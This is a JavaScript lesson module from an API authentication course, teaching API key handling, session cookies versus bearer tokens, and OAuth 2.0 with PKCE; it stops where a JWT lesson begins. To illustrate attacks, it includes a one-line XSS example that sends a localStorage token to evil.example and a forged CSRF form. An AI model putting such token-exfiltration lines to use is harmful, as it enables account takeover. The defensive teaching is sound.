// Module 07 · Authentication & Authorization (detailed)
export default {
'api-keys': {
  min: 12,
  learn: ['Explain what an API key identifies (a project or integration, not a person)', 'Generate high-entropy keys with recognisable prefixes', 'Store only hashes of keys on the server', 'Scope keys and separate test from live', 'Rotate and revoke keys without downtime', 'Know when API keys are the wrong tool'],
  met: ['Keys in plaintext', 'Blast radius', 'Rotation downtime', 'Leaked key detected'],
  nodes: {
    pos: { x: 120, y: 240, l: 'Restaurant POS', i: 'code', w: 170, sub: 'server-side' },
    gw: { x: 420, y: 240, l: 'API gateway', i: 'shield', w: 180, sub: 'checks key' },
    ks: { k: 'db', x: 420, y: 420, l: 'Key store', i: 'key', w: 170, h: 66 },
    api: { x: 720, y: 240, l: 'Menu API', i: 'server', w: 170 },
    gh: { x: 720, y: 90, l: 'Public repo', i: 'globe', w: 170 },
    k: { k: 'text', x: 820, y: 420, w: 330, l: 'KEY', t: 'X-API-Key: 12345' },
  },
  steps: [
    { tag: 'SETUP', n: 'Identify callers', h: 'Partners’ systems need to call the API',
      p: ['Thousands of restaurants run point-of-sale software that pushes menu changes and pulls new orders. These are **server-to-server** calls: no human is typing a password, and the POS runs unattended for months.', 'The API needs to know *which integration* is calling, to apply the right permissions, rate limits and billing, and to block one misbehaving integration without affecting others.', 'The simplest mechanism is an **API key**: a long secret string issued to each integration and sent with every request.'],
      c: ['key', 'An API key identifies an **application or integration**, not a person. It’s a long-lived shared secret.'],
      show: ['pos', 'api', 'k'], f: [['pos', 'api', 'acc2', 'who are you?']], m: ['—', '—', '—', '—'] },
    { tag: 'PROBLEM', n: 'Weak keys', h: 'Problem: guessable keys, stored in plaintext',
      p: ['The first version issued keys like `12345` and `rst42key`, stored them in a plain database column, and accepted them in the query string (`?key=12345`).', 'Short keys can be guessed. Plaintext storage means anyone with read access to the database, a backup or a log export has every partner’s credentials. Query-string keys end up in access logs, CDN logs and browser history (module 1).', 'And every key had full access to everything, so one leaked key could rewrite every restaurant’s menu.'],
      c: ['warn', 'Short keys, plaintext storage, keys in URLs and all-powerful keys are four separate vulnerabilities. Most leaked-key incidents involve at least two.'],
      o: { k: { s: 'bad', t: 'GET /v1/menus?key=12345\nDB: api_keys.key = "12345" (plaintext)\nscope: everything' } }, d: ['- Guessable', '- Plaintext at rest', '- In URLs', '- No scopes'], m: ['!all', '!everything', '?', '!no'] },
    { tag: 'SOLUTION', n: 'Good keys', h: 'Generate strong, recognisable keys',
      p: ['Generate keys from a cryptographically secure random source with at least 128 bits of entropy (e.g. 32 random bytes, base62-encoded). Add a recognisable **prefix** that says what it is and which environment: `fa_live_` or `fa_test_`, plus a short public key ID.', 'Prefixes let secret-scanning tools (GitHub secret scanning, internal scanners) detect leaked keys automatically, help support identify keys at a glance, and stop test keys being used in production.', 'Keys travel only in a header (`Authorization: Bearer fa_live_…` or `X-API-Key`), over HTTPS.'],
      c: ['tip', 'A prefix like `fa_live_` makes a leaked key detectable by scanners and obvious to humans.'],
      add: ['gw'], o: { k: { s: 'good', t: 'Authorization: Bearer fa_live_k7Qp_9xG2mT8vL0cR4nB…\n(32 random bytes · prefix · header only)' } }, f: [['pos', 'gw', 'good', 'header'], ['gw', 'api', 'good']], d: ['+ 256-bit random keys', '+ fa_live_ / fa_test_ prefixes', '+ Header only'], m: ['all', 'everything', '?', '+scannable'] },
    { tag: 'SOLUTION', n: 'Hash at rest', h: 'Store only a hash',
      p: ['Treat API keys like passwords: store a **hash**, never the key. Show the full key to the partner exactly once, at creation. Because keys are long and random (unlike human passwords), a fast hash like SHA-256 is sufficient; slow password hashes aren’t needed.', 'On each request, the gateway hashes the presented key and looks it up (indexing by the short key ID makes this efficient). Compare hashes in constant time.', 'Now a database leak exposes no usable credentials, and support staff can’t accidentally reveal keys because they never see them.'],
      c: ['key', 'Show once, store the hash. If the partner loses the key, issue a new one; never "look it up".'],
      add: ['ks'], o: { ks: { s: 'good', sub: 'sha256 only' } }, f: [['pos', 'gw', 'good'], ['gw', 'ks', 'acc2', 'hash lookup'], ['gw', 'api', 'good']], d: ['- Plaintext keys in DB', '+ SHA-256 hashes, shown once'], m: ['+none', 'everything', '?', 'scannable'] },
    { tag: 'SOLUTION', n: 'Scopes', h: 'Scope keys to the minimum',
      p: ['Each key gets **scopes** (`menu:write`, `orders:read`) and is bound to one restaurant or chain. A POS key can update its own menu and read its own orders, nothing else. A reporting integration gets `orders:read` only.', 'Optional extra restrictions: allowed IP ranges for server integrations, an expiry date, per-key rate limits.', 'Now the **blast radius** of a leak is one restaurant’s menu, not the entire platform.'],
      c: ['tip', 'Least privilege for keys: one integration, one owner, minimum scopes, optional IP allowlist.'],
      o: { k: { t: 'key fa_live_k7Qp… → restaurant rst_42\nscopes: menu:write, orders:read · ip: 203.0.113.0/24' }, gw: { sub: 'key + scope + owner' } }, m: ['none', '+one restaurant', '?', 'scannable'] },
    { tag: 'CASE', n: 'Leak', h: 'Case: the key pushed to GitHub',
      p: ['A POS vendor’s developer commits a config file with a live key to a public repository. Within minutes, GitHub’s secret scanning recognises the `fa_live_` prefix and notifies the platform through its partner program; automated scrapers that hunt for keys in public repos are often just as fast.', 'The platform’s endpoint automatically revokes the key and emails the owner. Because it was scoped to one restaurant’s menu, the potential damage was small, and logs show no requests from unknown IPs before revocation.', 'Without the prefix, the key would have sat there until someone malicious found it.'],
      c: ['warn', 'Assume keys will leak. Prefixes + secret scanning + scoping + fast revocation turn a leak into a non-event.'],
      add: ['gh'], o: { gh: { s: 'bad', badge: 'LEAKED' }, ks: { badge: 'REVOKED' } }, f: [['pos', 'gh', 'bad', 'git push'], ['gh', 'gw', 'acc2', 'scanner alert'], ['gw', 'ks', 'good', 'revoke']], m: ['none', 'one restaurant', '?', '+in minutes'] },
    { tag: 'SOLUTION', n: 'Rotation', h: 'Rotate without downtime',
      p: ['Keys should be rotated periodically and immediately after any suspected exposure. To avoid downtime, allow **two active keys** per integration: create the new key, deploy it to the POS, verify traffic uses it (the dashboard shows "last used" per key), then revoke the old one.', 'Show creation date, last-used time and last-used IP per key in the developer portal, so owners can spot unused or suspicious keys.', 'Expire keys that haven’t been used for, say, 90 days, after warning the owner.'],
      c: ['key', 'Two keys overlapping during rotation = zero downtime. "Last used" visibility makes cleanup safe.'],
      o: { ks: { badge: null, sub: '2 active per integration' }, gh: { s: 'dim', badge: null }, k: { t: 'key A (old): last used 3 days ago → revoke\nkey B (new): last used 2 min ago' } }, f: [['pos', 'gw', 'good', 'new key'], ['gw', 'ks', 'acc2'], ['gw', 'api', 'good']], d: ['+ Overlapping keys for rotation', '+ Last-used tracking'], m: ['none', 'one restaurant', '+0', 'in minutes'] },
    { tag: 'TRADE-OFF', n: 'Limits', h: 'Trade-off: when API keys are the wrong tool',
      p: ['API keys identify an *application*. They don’t identify a *user*, and they don’t let a user grant limited access to a third party. For "let this delivery-tracking app see my orders", you need OAuth (later in this module).', 'Never embed API keys in mobile apps or browser JavaScript: anything shipped to a client is extractable. Client apps should authenticate users and receive short-lived tokens instead. Keys in client apps can only be "publishable" keys with near-zero privileges (like a maps key restricted to your app’s bundle ID).', 'Keys are also long-lived by nature; for high-risk operations prefer short-lived credentials (OAuth client credentials, mTLS).'],
      c: ['warn', 'An API key inside a mobile app or web page is a public value. Only use keys from servers you control.'],
      table: [['Use case', 'Good fit'], ['Partner server → your API', 'API key (scoped) or OAuth client credentials'], ['Your mobile app → your API', 'User login + short-lived tokens'], ['Third-party app acting for a user', 'OAuth 2.0 authorization code'], ['Service → service, high security', 'mTLS or OAuth client credentials']] },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: API keys',
      table: [['Practice', 'Why'], ['≥128-bit random, prefixed', 'Unguessable, scannable'], ['Header only, HTTPS', 'Not in logs/URLs'], ['Store SHA-256 hash, show once', 'DB leak ≠ credential leak'], ['Scopes + owner + optional IP', 'Small blast radius'], ['Two active keys, last-used', 'Rotation without downtime'], ['Servers only', 'Clients can’t keep secrets']],
      c: ['key', 'API keys are simple, but only safe when generated, stored, scoped and rotated like the credentials they are.'],
      o: { k: { s: 'good', t: 'fa_live_… · hashed · scoped · rotatable · server-side only' } }, f: [['pos', 'gw', 'good'], ['gw', 'ks', 'acc2'], ['gw', 'api', 'good']], m: ['+none', '+one restaurant', '+0', '+in minutes'] },
  ],
  code: { title: 'PYTHON', src: `import secrets, hashlib, hmac

def create_key(env="live"):
    key_id = secrets.token_hex(4)                     # public, for lookup
    secret = secrets.token_urlsafe(32)                # 256 bits of entropy
    full = f"fa_{env}_{key_id}_{secret}"
    store(key_id=key_id, sha256=hashlib.sha256(full.encode()).hexdigest(),
          scopes=["menu:write", "orders:read"], owner="rst_42")
    return full                                       # shown to the partner ONCE

def verify(presented: str):
    try: _, env, key_id, _ = presented.split("_", 3)
    except ValueError: return None
    row = lookup(key_id)
    if not row or row.revoked: return None
    digest = hashlib.sha256(presented.encode()).hexdigest()
    return row if hmac.compare_digest(digest, row.sha256) else None` },
  quiz: [
    ['What does an API key identify?', ['A specific human user', 'An application or integration', 'A device'], 1, 'Keys identify the calling app, not a person.'],
    ['How should API keys be stored on the server?', ['Plaintext, for support', 'Encrypted and shown on request', 'As a hash, with the key shown only once'], 2, 'A database leak then exposes nothing usable.'],
    ['Why is a key prefix like fa_live_ useful?', ['It speeds up lookups', 'Secret scanners can detect leaked keys automatically', 'It encrypts the key'], 1, 'Recognisable format enables detection.'],
  ],
},

'sessions-tokens': {
  min: 12,
  learn: ['Compare server sessions with cookies and bearer tokens', 'Set secure cookie flags: HttpOnly, Secure, SameSite', 'Explain CSRF and why cookies need protection against it', 'Use short-lived access tokens with refresh tokens', 'Store tokens safely on mobile and web', 'Choose an approach per client type'],
  met: ['Token lifetime', 'XSS can steal', 'CSRF risk', 'Revocation'],
  nodes: {
    web: { x: 120, y: 130, l: 'Web app', i: 'globe', w: 150, sub: 'browser' },
    mob: { x: 120, y: 350, l: 'Mobile app', i: 'chat', w: 150 },
    auth: { x: 430, y: 240, l: 'Auth service', i: 'lock', w: 170 },
    api: { x: 720, y: 240, l: 'Orders API', i: 'server', w: 170 },
    ss: { k: 'db', x: 720, y: 420, l: 'Session store', i: 'db', w: 170, h: 66 },
    t: { k: 'text', x: 560, y: 80, w: 560, l: 'CREDENTIAL', t: '' },
  },
  steps: [
    { tag: 'SETUP', n: 'After login', h: 'After login, how does the API remember you?',
      p: ['A customer signs in with phone number and OTP. On the next request, how does the API know it’s the same person? HTTP is stateless, so every request must carry some proof of identity.', 'Two broad families exist. **Session cookies**: the server creates a session record and gives the browser a random session ID in a cookie; the browser sends it automatically. **Bearer tokens**: the server issues a token (often a signed JWT) that the client stores and sends in the `Authorization` header.', 'Both work. They have different strengths and very different security pitfalls.'],
      c: ['key', 'Cookie sessions: browser sends automatically, server looks up state. Bearer tokens: client sends explicitly, server verifies the token.'],
      show: ['web', 'mob', 'auth', 'api', 't'], f: [['web', 'auth', 'acc2', 'login'], ['mob', 'auth', 'acc2', 'login']], m: ['—', '—', '—', '—'] },
    { tag: 'CONCEPT', n: 'Cookie sessions', h: 'Session cookies',
      p: ['After login, the server stores `{session_id → user, expiry}` in a shared store and responds with `Set-Cookie: sid=Rk2…; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=1209600`. The browser attaches `Cookie: sid=Rk2…` to every request to that site.', '**HttpOnly** stops JavaScript reading the cookie, so a cross-site scripting (XSS) bug can’t steal it. **Secure** sends it only over HTTPS. **SameSite** limits sending it on cross-site requests, a key defence against CSRF.', 'Revocation is easy: delete the session record, and the user is logged out everywhere instantly.'],
      c: ['tip', 'Always set HttpOnly, Secure and SameSite on session cookies. Missing flags are among the most common findings in security reviews.'],
      add: ['ss'], o: { t: { s: 'acc', t: 'Set-Cookie: sid=Rk2…; HttpOnly; Secure; SameSite=Lax; Max-Age=1209600' } }, f: [['web', 'api', 'acc2', 'Cookie: sid'], ['api', 'ss', 'acc2', 'lookup']], d: ['+ Server session + secure cookie'], m: ['14 d', '+no (HttpOnly)', '?', '+instant'] },
    { tag: 'PROBLEM', n: 'CSRF', h: 'Problem: cookies are sent automatically — to attackers too',
      p: ['Because browsers attach cookies automatically, a malicious page can make the user’s browser send a request to your API, with the user’s cookie, without the user knowing: a hidden form that POSTs to `/v1/me/addresses`. This is **cross-site request forgery (CSRF)**.', 'The attacker can’t read the response, but they don’t need to: the address is changed, or an order is placed.', '`SameSite=Lax` (the default in modern browsers) blocks cookies on most cross-site POSTs, which stops the classic attack. For defence in depth, state-changing endpoints also require a **CSRF token** or a custom header (like `X-Requested-With`) that cross-site forms can’t set, and the server checks `Origin`.'],
      c: ['warn', 'Cookie-authenticated APIs need CSRF defences: SameSite cookies plus an anti-CSRF token or custom header on state-changing requests.'],
      o: { t: { s: 'bad', t: 'evil.example: <form action="https://api.foodapp.example/v1/me/addresses" method=POST>\n→ browser attaches sid cookie automatically' } }, f: [['web', 'api', 'bad', 'forged POST + cookie']], m: ['14 d', 'no', '!yes', 'instant'] },
    { tag: 'CONCEPT', n: 'Bearer tokens', h: 'Bearer tokens',
      p: ['A **bearer token** is sent explicitly: `Authorization: Bearer eyJ…`. "Bearer" means whoever holds it can use it, like cash. Browsers never attach it automatically, so CSRF doesn’t apply.', 'Tokens can be **opaque** (a random string the API checks with the auth service) or **self-contained** (a signed JWT the API verifies locally, next lessons). They work equally well for mobile apps, single-page apps, CLIs and server integrations, and across domains.', 'The catch: the client must store the token somewhere, and wherever it’s stored, it must be protected.'],
      c: ['key', 'Bearer tokens avoid CSRF but must be stored carefully. Whoever has the token *is* the user until it expires.'],
      o: { t: { s: 'acc', t: 'Authorization: Bearer eyJhbGciOiJSUzI1NiIs…' } }, f: [['mob', 'api', 'acc2', 'Bearer token'], ['web', 'api', 'acc2', 'Bearer token']], m: ['?', '?', '+no', '?'] },
    { tag: 'PROBLEM', n: 'Long tokens', h: 'Problem: a 30-day token in localStorage',
      p: ['The web app stores a bearer token valid for 30 days in `localStorage`. Any XSS bug, even in a third-party analytics script, can read it with one line of JavaScript and send it to an attacker, who then has 30 days of access. Self-contained tokens can’t easily be revoked before expiry.', 'Long-lived bearer tokens turn every small leak into a long-lasting breach.'],
      c: ['warn', 'Don’t keep long-lived bearer tokens in localStorage. Any XSS can read it.'],
      o: { t: { s: 'bad', t: 'localStorage.token = "eyJ…" (expires in 30 days)\nXSS: fetch("https://evil.example/?t="+localStorage.token)' } }, f: [['web', 'api', 'bad']], m: ['!30 d', '!yes', 'no', '!hard'] },
    { tag: 'SOLUTION', n: 'Access + refresh', h: 'Solution: short access tokens + refresh tokens',
      p: ['Issue a **short-lived access token** (5–15 minutes) used on every API call, plus a **refresh token** used only to get new access tokens from the auth service. A stolen access token expires quickly.', 'Refresh tokens are long-lived but sent only to the auth endpoint, can be revoked server-side (logout, password change, suspicious activity), and should be **rotated**: each use returns a new refresh token and invalidates the old one. If an old refresh token is ever reused, that signals theft, and the whole token family is revoked.', 'On mobile, store tokens in the platform’s secure storage (Keychain on iOS, Keystore-backed storage on Android). In browsers, the common recommendation is to keep refresh tokens out of JavaScript entirely, for example in an HttpOnly cookie handled by a backend-for-frontend.'],
      c: ['key', 'Access token: short, sent everywhere. Refresh token: long, sent only to auth, rotated, revocable.'],
      o: { t: { s: 'good', t: 'access_token: 10 min (Authorization header)\nrefresh_token: 30 d, rotated on use, revocable\nmobile: Keychain / Keystore · web: HttpOnly cookie via BFF' } }, f: [['mob', 'api', 'good', 'access 10 min'], ['mob', 'auth', 'acc2', 'refresh + rotate'], ['web', 'auth', 'acc2', 'BFF cookie']], d: ['+ 10-minute access tokens', '+ Rotating refresh tokens', '+ Secure storage per platform'], m: ['+10 min', '+no', 'no', '+refresh revocable'] },
    { tag: 'CASE', n: 'Lost phone', h: 'Case: "I lost my phone"',
      p: ['A customer reports their phone stolen. Support clicks "sign out all devices". The auth service revokes all of the user’s refresh tokens and sessions.', 'Any access token already issued to the stolen phone keeps working for at most 10 minutes, then the app’s refresh attempt fails and it’s signed out. For high-risk actions (changing the phone number, adding a payment method), the API requires a fresh login regardless of token age.', 'The short-lived-token design turns "revoke everywhere" into a policy you can actually enforce.'],
      c: ['tip', 'Require recent authentication (step-up) for sensitive actions, independent of token validity.'],
      o: { mob: { s: 'bad', badge: 'STOLEN' }, auth: { s: 'good', badge: 'ALL REVOKED' }, t: { t: 'refresh tokens: revoked · access token: expires ≤ 10 min · sensitive actions: re-login' } }, f: [['mob', 'auth', 'bad', 'refresh rejected']], m: ['10 min', 'no', 'no', '+≤10 min'] },
    { tag: 'TRADE-OFF', n: 'Choosing', h: 'Trade-off: which approach for which client?',
      p: ['**Browser app on your own domain**: secure session cookies (or a BFF that holds tokens server-side) are often the safest and simplest: HttpOnly protects against token theft, SameSite + CSRF tokens protect against forgery.', '**Mobile apps, CLIs, third-party integrations**: bearer tokens from OAuth, with short access tokens and rotating refresh tokens in secure storage.', '**Server-to-server**: API keys or OAuth client credentials (next lesson). Mixed products often use more than one approach, with the API accepting both cookies (from the web BFF) and bearer tokens (from apps).'],
      c: ['key', 'Pick per client: cookies for first-party browsers, bearer tokens for apps and integrations, keys/client credentials for servers.'],
      table: [['', 'Session cookie', 'Bearer token'], ['Sent by', 'Browser automatically', 'Client code explicitly'], ['CSRF', 'Needs defences', 'Not applicable'], ['XSS theft', 'Protected (HttpOnly)', 'Possible if JS-readable'], ['Cross-domain / mobile', 'Awkward', 'Natural'], ['Revocation', 'Instant (delete session)', 'Via short expiry + refresh revocation']],
      o: { mob: { s: '', badge: null }, auth: { badge: null } } },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: sessions vs tokens',
      table: [['Practice', 'Why'], ['HttpOnly; Secure; SameSite cookies', 'Stop theft by JS, plaintext, cross-site use'], ['CSRF token / custom header + Origin check', 'Block forged cookie requests'], ['Short access tokens (≤15 min)', 'Limit damage from theft'], ['Rotating, revocable refresh tokens', 'Long sessions with control'], ['Secure storage (Keychain/Keystore, BFF)', 'Keep tokens away from attackers'], ['Step-up auth for sensitive actions', 'Defence beyond token validity']],
      c: ['key', 'Every credential gets stolen eventually; design so a stolen one is short-lived and revocable.'],
      f: [['web', 'auth', 'acc2'], ['mob', 'auth', 'acc2'], ['web', 'api', 'good'], ['mob', 'api', 'good'], ['api', 'ss', 'acc2']], m: ['+10 min', '+no', '+no', '+fast'] },
  ],
  code: { title: 'EXPRESS', src: `// Web: secure session cookie
res.cookie('sid', sessionId, {
  httpOnly: true, secure: true, sameSite: 'lax', path: '/', maxAge: 14 * 864e5,
});

// CSRF defence for cookie-authenticated, state-changing requests
app.use((req, res, next) => {
  if (['POST', 'PUT', 'PATCH', 'DELETE'].includes(req.method) && req.cookies.sid) {
    if (req.get('Origin') !== 'https://foodapp.example' || req.get('X-CSRF-Token') !== req.session.csrf)
      return res.status(403).json({ type: '/problems/csrf', title: 'CSRF check failed' });
  }
  next();
});

// Mobile: short access token + rotating refresh token
// POST /oauth/token  grant_type=refresh_token&refresh_token=…  → new access (10 min) + NEW refresh` },
  quiz: [
    ['Which cookie flag prevents JavaScript from reading the session cookie?', ['Secure', 'HttpOnly', 'SameSite'], 1, 'HttpOnly defends against XSS token theft.'],
    ['Why don’t bearer tokens in the Authorization header suffer from CSRF?', ['They are encrypted', 'Browsers don’t attach them automatically to cross-site requests', 'They expire quickly'], 1, 'CSRF relies on automatic credentials.'],
    ['What is the main reason for short-lived access tokens?', ['Smaller headers', 'A stolen token is only useful briefly', 'Faster verification'], 1, 'Limit the window of misuse.'],
  ],
},

'oauth2': {
  min: 14,
  learn: ['Explain the problem OAuth solves: delegated, limited access without sharing passwords', 'Name the roles: resource owner, client, authorization server, resource server', 'Walk through the authorization code flow with PKCE', 'Use client credentials for machine-to-machine access', 'Request and enforce scopes; use refresh tokens', 'Avoid deprecated flows and common OAuth mistakes'],
  met: ['Password shared', 'Access scope', 'User can revoke', 'Flow'],
  nodes: {
    user: { k: 'user', x: 90, y: 240, l: 'Customer', n: 1 },
    app: { x: 300, y: 240, l: 'TrackMyFood app', i: 'chat', w: 180, sub: 'third-party client' },
    as: { x: 600, y: 100, l: 'Authorization server', i: 'lock', w: 220, sub: 'auth.foodapp.example' },
    rs: { x: 600, y: 380, l: 'Orders API', i: 'server', w: 200, sub: 'resource server' },
    t: { k: 'text', x: 860, y: 240, w: 260, l: 'TOKEN', t: '' },
  },
  steps: [
    { tag: 'SETUP', n: 'Third-party app', h: 'A third-party app wants your orders',
      p: ['A startup builds "TrackMyFood", an app that shows your delivery status from several platforms in one place. To read your orders from our platform, it needs access to *your* account.', 'The terrible old way: the app asks for your foodapp password and logs in as you. It can then do anything you can, forever, including placing orders and changing your address; you can’t revoke it without changing your password; and if the startup is breached, so is your account.', '**OAuth 2.0** exists to solve exactly this: give an app limited, revocable access to your data without giving it your password.'],
      c: ['key', 'OAuth 2.0 is a framework for **delegated authorization**: a user grants an app a scoped, revocable token instead of sharing credentials.'],
      show: ['user', 'app', 'rs'], o: { app: { s: 'bad', badge: 'WANTS PASSWORD' } }, f: [['user', 'app', 'bad', 'password?'], ['app', 'rs', 'bad', 'logs in as user']], m: ['!yes', '!everything', '!no', '—'] },
    { tag: 'CONCEPT', n: 'Roles', h: 'The four roles',
      p: ['**Resource owner**: the customer, who owns the orders. **Client**: TrackMyFood, the app requesting access (registered with us, with a client ID). **Authorization server**: `auth.foodapp.example`, which authenticates the user, asks for consent and issues tokens. **Resource server**: the Orders API, which accepts tokens and serves data.', 'The user only ever types their password (or OTP) into **our** authorization server’s page, never into the third-party app. The app receives an **access token** with specific **scopes** (`orders:read`) and an expiry.', 'Separating the authorization server from the API means every API can trust one place for identity and consent.'],
      c: ['tip', 'Users authenticate at the authorization server; apps only ever see tokens.'],
      add: ['as'], o: { app: { s: '', badge: null } }, f: [['user', 'as', 'acc2', 'logs in here'], ['as', 'app', 'acc2', 'token'], ['app', 'rs', 'acc2', 'Bearer token']], m: ['no', '?', '?', 'roles'] },
    { tag: 'SOLUTION', n: 'Auth code ①', h: 'Authorization code flow: send the user to log in',
      p: ['When the user taps "Connect foodapp", TrackMyFood opens the system browser to `https://auth.foodapp.example/authorize?response_type=code&client_id=trackmyfood&redirect_uri=https://trackmyfood.app/cb&scope=orders:read&state=x7Fq…&code_challenge=…&code_challenge_method=S256`.', 'The user logs in on our page (with MFA if enabled) and sees a **consent screen**: "TrackMyFood wants to: read your orders. It will not be able to place orders or see payment details." They approve.', 'The `state` value protects against CSRF on the redirect; the `code_challenge` is part of PKCE, explained next.'],
      c: ['key', 'Use the **system browser** (or an in-app browser tab), never an embedded web view the app controls, so the app can’t read what the user types.'],
      o: { as: { s: 'acc', badge: 'CONSENT' }, t: { t: 'scope requested: orders:read' } }, f: [['app', 'as', 'acc2', '/authorize?…'], ['user', 'as', 'good', 'login + approve']], d: ['+ Redirect to authorization server', '+ Consent screen with scopes'], m: ['+no', 'orders:read', '?', 'auth code'] },
    { tag: 'SOLUTION', n: 'Auth code ②', h: 'Exchange the code for tokens (with PKCE)',
      p: ['The authorization server redirects back to `https://trackmyfood.app/cb?code=SplxlOB…&state=x7Fq…`. The app checks `state` matches, then POSTs the **authorization code** to the token endpoint along with the `code_verifier`.', '**PKCE** (Proof Key for Code Exchange): before starting, the app generated a random `code_verifier` and sent only its SHA-256 hash (`code_challenge`). Now it proves it’s the same app by revealing the verifier. An attacker who intercepts the code (e.g. via a malicious app registered for the same redirect scheme) can’t redeem it without the verifier.', 'The response: `{"access_token":"…","token_type":"Bearer","expires_in":600,"refresh_token":"…","scope":"orders:read"}`.'],
      c: ['key', 'PKCE binds the code to the app that started the flow. It’s required for mobile and browser apps and recommended for all clients.'],
      o: { as: { s: 'good', badge: null }, t: { s: 'good', t: 'access_token (10 min)\nrefresh_token (rotating)\nscope: orders:read' } }, f: [['as', 'app', 'acc2', 'redirect ?code='], ['app', 'as', 'acc2', 'code + verifier'], ['as', 'app', 'good', 'tokens']], d: ['+ Code exchanged at token endpoint', '+ PKCE verifier proves origin'], m: ['no', 'orders:read', '?', 'code + PKCE'] },
    { tag: 'SOLUTION', n: 'Call the API', h: 'Calling the API with the access token',
      p: ['TrackMyFood calls `GET /v1/me/orders` with `Authorization: Bearer <access_token>`. The Orders API validates the token (signature and expiry for a JWT, or introspection for an opaque token), checks it was issued for this API (the **audience**), and checks the scope `orders:read` covers this endpoint.', 'A request to `POST /v1/orders` with the same token gets `403` with `WWW-Authenticate: Bearer error="insufficient_scope", scope="orders:write"`.', 'When the access token expires, the app uses the refresh token to get a new one, without asking the user again.'],
      c: ['tip', 'Resource servers must check **scope and audience**, not just "is this a valid token". A valid token for another API, or without the right scope, must be rejected.'],
      o: { rs: { s: 'good', badge: 'SCOPE OK' } }, f: [['app', 'rs', 'good', 'GET /v1/me/orders'], ['rs', 'app', 'good', '200']], m: ['no', '+orders:read', '?', 'auth code + PKCE'] },
    { tag: 'CONCEPT', n: 'Revocation', h: 'The user stays in control',
      p: ['In account settings, the customer sees "Connected apps: TrackMyFood — read your orders — connected 3 weeks ago" and a "Disconnect" button. Disconnecting revokes the refresh token; the current access token expires within minutes.', 'The user’s password never left our system, so changing it isn’t needed. If TrackMyFood is breached, attackers get short-lived, read-only tokens, which we can revoke in bulk for that client ID.', 'This is the real promise of OAuth: limited, visible, revocable delegation.'],
      c: ['key', 'Show users which apps have access, with which scopes, and let them revoke it.'],
      o: { as: { s: 'good', badge: 'REVOCABLE' }, rs: { badge: null } }, m: ['+no', 'orders:read', '+yes', 'auth code + PKCE'] },
    { tag: 'SOLUTION', n: 'Client credentials', h: 'Machine-to-machine: client credentials',
      p: ['Not every OAuth client acts for a user. The restaurant analytics service calls the Orders API as itself. It uses the **client credentials** grant: `POST /oauth/token` with `grant_type=client_credentials`, its client ID and secret (or a signed JWT assertion / mTLS), and requested scopes.', 'It receives a short-lived access token for itself. Compared with a static API key, tokens expire automatically, scopes are standard, and all services use the same validation path.', 'There’s no user and no refresh token: the service simply requests a new token when the old one expires.'],
      c: ['tip', 'Client credentials = OAuth for services. Short-lived tokens instead of long-lived keys on every call.'],
      o: { user: { s: 'dim' }, app: { l: 'Analytics service', sub: 'confidential client' }, t: { t: 'grant_type=client_credentials\nscope: orders:read:aggregate · expires_in: 900' } }, f: [['app', 'as', 'acc2', 'client id + secret'], ['as', 'app', 'good', 'token'], ['app', 'rs', 'good', 'Bearer']], m: ['no', 'service scope', 'yes', 'client credentials'] },
    { tag: 'PROBLEM', n: 'Old flows', h: 'Flows and mistakes to avoid',
      p: ['The **implicit flow** (tokens returned directly in the redirect URL fragment) and the **resource owner password credentials** grant (the app collects the user’s password) are deprecated by current best practice (OAuth 2.0 Security BCP, and removed in the OAuth 2.1 draft). Use authorization code + PKCE instead.', 'Common mistakes: not validating `redirect_uri` exactly (open redirects leak codes); missing `state` (CSRF on login); accepting tokens without checking audience; requesting huge scopes "just in case"; storing client secrets in mobile apps (public clients can’t keep secrets, which is why PKCE exists).', 'For login (who the user *is*), use **OpenID Connect**, a layer on top of OAuth that adds an ID token; OAuth alone is about access, not identity.'],
      c: ['warn', 'Don’t use implicit or password grants. Exact redirect URI matching, state, PKCE and audience checks are non-negotiable.'],
      o: { user: { s: '' }, app: { l: 'TrackMyFood app', sub: 'third-party client', s: 'bad' }, t: { s: 'bad', t: '✗ implicit flow  ✗ password grant  ✗ wildcard redirect_uri\n✗ client secret in mobile app  ✗ no audience check' } }, m: ['no', 'orders:read', 'yes', '—'] },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: OAuth 2.0 flows',
      table: [['Flow', 'Use for', 'Key points'], ['Authorization code + PKCE', 'Apps acting for a user (mobile, SPA, web)', 'System browser, state, exact redirect, consent'], ['Client credentials', 'Service acting as itself', 'Short-lived tokens, service scopes'], ['Refresh token', 'Renew access without re-login', 'Rotate, revoke on disconnect'], ['Implicit / password', 'Nothing (deprecated)', 'Replace with code + PKCE']],
      notes: ['OpenID Connect adds identity (ID tokens, userinfo) on top of OAuth 2.0.'],
      c: ['key', 'OAuth gives apps scoped, revocable tokens; users never share passwords with third parties.'],
      o: { app: { s: 'good' }, as: { s: 'good' }, rs: { s: 'good' }, t: { s: 'good', t: 'code + PKCE · scopes · short access · rotating refresh · revocable' } }, f: [['user', 'as', 'good'], ['as', 'app', 'good'], ['app', 'rs', 'good']], m: ['+no', '+minimal', '+yes', '+code + PKCE'] },
  ],
  code: { title: 'HTTP', src: `# 1. Send user to the authorization server (PKCE: S256 hash of a random verifier)
GET https://auth.foodapp.example/authorize?response_type=code&client_id=trackmyfood
    &redirect_uri=https://trackmyfood.app/cb&scope=orders:read&state=x7Fq9
    &code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256

# 2. Redirect back:  https://trackmyfood.app/cb?code=SplxlOBeZQ&state=x7Fq9

# 3. Exchange code + verifier for tokens
POST https://auth.foodapp.example/oauth/token
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=SplxlOBeZQ&redirect_uri=https://trackmyfood.app/cb
&client_id=trackmyfood&code_verifier=dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk

# 4. Call the API
GET https://api.foodapp.example/v1/me/orders
Authorization: Bearer eyJhbGciOiJSUzI1NiIs...` },
  quiz: [
    ['Which flow should a mobile app use to access a user’s data?', ['Implicit', 'Authorization code with PKCE', 'Password grant'], 1, 'PKCE protects public clients.'],
    ['What does PKCE protect against?', ['Slow tokens', 'An intercepted authorization code being redeemed by another app', 'Expired refresh tokens'], 1, 'Only the holder of the verifier can redeem the code.'],
    ['A backend service calls an API as itself, with no user. Which grant?', ['Authorization code', 'Client credentials', 'Refresh token only'], 1, 'Machine-to-machine.'],
  ],
},

'jwt': {
  min: 13,
